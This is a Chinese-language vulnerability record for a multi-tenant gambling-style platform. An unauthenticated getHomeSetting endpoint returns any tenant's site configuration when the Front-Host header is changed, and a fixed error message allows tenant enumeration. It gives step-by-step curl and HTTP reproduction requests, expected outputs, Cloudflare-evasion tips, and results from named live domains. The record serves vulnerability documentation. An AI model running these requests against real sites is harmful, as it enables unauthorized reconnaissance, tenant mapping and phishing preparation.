# 666RS/JJRS/ZZPK 多租户平台 GET /api/index/getHomeSetting 未鉴权 + Front-Host 跨租户配置读取

> 关联：KB 1079（同平台用 getHomeSetting 定租户）、KB 1062（同平台 /public 源码回显）。本条独立记录「单请求头切换租户读配置」这一缺陷本身。

## 一句话

同一 ThinkPHP6 多租户后端的 `GET /api/index/getHomeSetting` 免鉴权，租户归属由客户端可控的 `Front-Host` 请求头决定。从任意一个平台前端域出发，只改这一个头即可读到其它租户的完整站点配置；未知主机返回固定 `merchant not found`，可当租户查询 oracle。

## 前置条件

- 任一该平台前端域公网 HTTPS 可达（Cloudflare 通配前置亦可，Host/SNI 保持该域即可）。
- 无需任何账号、Cookie、Access-Token 或签名；`ts`/`sign` 都不参与该校验。
- 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`；requests 设 `trust_env=False`、`verify=False`。

## 第 0 步 基线：确认接口免鉴权 + 本域租户

```http
GET /api/index/getHomeSetting HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
User-Agent: Mozilla/5.0
```

```json
{"code":1,"data":{"site_title":"<品牌名>","site_icon":"https://<cdn>/uploads/<租户号>/..."}}
```

判据：零凭据 200 + `code=1`；`data.site_title` 与 `site_icon` 里的 `uploads/<租户号>/` 前缀即本域租户归属。

## 第 1 步 跨租户：只改 Front-Host

```bash
for fh in <FH1> <FH2> <FH3>; do
  curl -sk --noproxy '*' \
    -H "Front-Host: $fh" \
    -o "out_$fh.json" \
    -w "%{http_code} %{size_download} $fh\n" \
    "https://<HOST>/api/index/getHomeSetting"
done
```

判据：200 + `code=1`，且 `data.site_title`、`uploads/<租户号>/` 与基线不同、返回体大小明显不同 → 跨租户读取成立。

## 第 2 步 阴性对照 + 租户 oracle

```bash
curl -sk --noproxy '*' -H 'Front-Host: <不存在的域名>' \
  "https://<HOST>/api/index/getHomeSetting"
```

```json
{"code":404,"data":[],"msg":"merchant not found 1：<host>"}
```

固定格式的 `merchant not found` 证明上一步的 200 是按头真实查租户，而非 catch-all / SPA 回落。该回显本身也可用于租户枚举（存在=200，不存在=固定 404 文案）。

## 第 3 步 边界证明：租户头只管配置，不能越权用户数据

```http
POST /api/user/getUserInfo HTTP/1.1
Host: <HOST>
Front-Host: <另一租户前端域>
Access-Token: <本租户有效 token>
Content-Type: application/json

{}
```

```json
{"code":4,"data":[],"msg":"Access-Token expire"}
```

- 同 token 配本租户 Front-Host → 200，返回自身 user_id；
- 同 token 换别租户 Front-Host → `Access-Token expire`（双向互测均如此）；
- 认证通过后 `GET/POST /api/user/getMerchantSecretKey` → 404（ThinkPHP 错误页，路由不存在）。

→ 用户数据严格按 token 所属租户校验，Front-Host 不能跨租户越权，故本条是配置信息泄露 / 租户枚举，不是跨租户数据访问。

## 判据（缺一不可）

1. 零凭据 `getHomeSetting` 返回 `code=1` + 非空 `data`；
2. 仅修改 `Front-Host` 即得到另一租户的 `site_title` 与 `uploads/<租户号>/`；
3. 不存在的 `Front-Host` 返回固定 `merchant not found`，排除 catch-all 假阳性；
4. 同一 token 换 `Front-Host` 即 `Access-Token expire`（边界成立）。

## 常见失败原因

| 现象 | 原因 / 下一步 |
|---|---|
| 404 / 555B | Host/SNI 不对，或该域不是该平台；换已知前端域 |
| 200 但返回 HTML | 路径错或命中了其它服务；正确后端 `/api/index.php` 应回 47B `{"code":4,"msg":"Access-Token empty"}` |
| 所有 Front-Host 都回同一内容 | 单租户或 catch-all，不是多租户后端；补做阴性对照再判定 |
| Cloudflare challenge | 换出口 + 正常浏览器 UA；必要时 `--resolve` 到真实 A 记录按业务域发 SNI/Host |
| 换 FH 后用户接口 token expire 就认为"没洞" | 误判——配置接口本身不需要 token，token 只用于用户数据接口 |

## 影响与边界

- 影响：跨租户读到全套站点配置——品牌文案、客服图标、官方 Telegram/WhatsApp 渠道、App 下载域、充值模板、资源路径中的租户号；可用于白标站群测绘、租户枚举、钓鱼/社工素材收集。
- 边界：泄露内容不含密钥与用户数据；用户数据按 token 所属租户严格校验，不能借此跨租户读取。定位为 low 的信息泄露。

## 观测样本（本次实测）

| Front-Host | 结果 | 租户 |
|---|---|---|
| 本域 | 200 / 4553B，site_title=666RS.COM | 30005 |
| jjrs3rk.com | 200 / 5202B，site_title=JJRS.COM | 30002 |
| zzpknavi.com（另有 3 个同租户域返回同一 sha） | 200 / 3741B，site_title=ZZPK.COM | 30013 |
| zzpk.vip（阴性） | 200 / 62B，merchant not found 1：zzpk.vip | — |